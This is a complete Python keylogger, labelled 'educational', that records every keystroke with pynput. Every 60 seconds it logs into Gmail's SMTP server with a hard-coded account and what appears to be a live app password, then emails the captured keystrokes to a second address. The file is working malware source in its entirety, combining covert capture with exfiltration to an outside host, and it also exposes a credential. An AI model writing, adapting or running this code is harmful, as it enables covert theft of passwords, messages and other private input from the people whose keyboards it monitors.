# --- IMPORTS ---
import pynput.keyboard
import logging
import smtplib
import threading
import time
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders

# --- CONFIGURATION ---
LOG_FILE = "keylog.txt"
REPORT_INTERVAL = 60  # seconds
EMAIL_ADDRESS = "adithcp591@gmail.com"  # The email you send FROM
APP_PASSWORD = "plto euuo lmhm wkaa"      # Your generated app password
RECIPIENT_EMAIL = "quickhive1@gmail.com" # The email you send TO

class KeyLogger:
    def __init__(self, interval, email, password, recipient):
        self.interval = interval
        self.log = ""
        self.email = email
        self.password = password
        self.recipient = recipient

    def append_to_log(self, key_stroke):
        self.log = self.log + key_stroke

    def on_press(self, key):
        """Callback function for key presses."""
        try:
            current_key = str(key.char)
        except AttributeError:
            if key == pynput.keyboard.Key.space:
                current_key = " "
            elif key == pynput.keyboard.Key.enter:
                current_key = "\n"
            else:
                current_key = f" [{str(key)}] "
        
        self.append_to_log(current_key)

    def send_mail(self, email, password, recipient, message):
        """Sends the log file via email."""
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(email, password)
        server.sendmail(email, recipient, message)
        server.quit()
        print(f"Log sent to {recipient}")

    def report(self):
        """Collects logs and sends email, then resets the log."""
        if self.log: # only send if there is something to report
            print("Creating report...")
            self.send_mail(self.email, self.password, self.recipient, f"Subject: Keylogger Report\n\n{self.log}")
        self.log = "" # Reset the log
        timer = threading.Timer(self.interval, self.report)
        timer.start()

    def start(self):
        """Starts the keylogger and the reporting timer."""
        keyboard_listener = pynput.keyboard.Listener(on_press=self.on_press)
        with keyboard_listener:
            self.report()
            keyboard_listener.join()

if __name__ == "__main__":
    print("Starting the educational keylogger. It will send a report every 60 seconds.")
    my_keylogger = KeyLogger(REPORT_INTERVAL, EMAIL_ADDRESS, APP_PASSWORD, RECIPIENT_EMAIL)
    my_keylogger.start()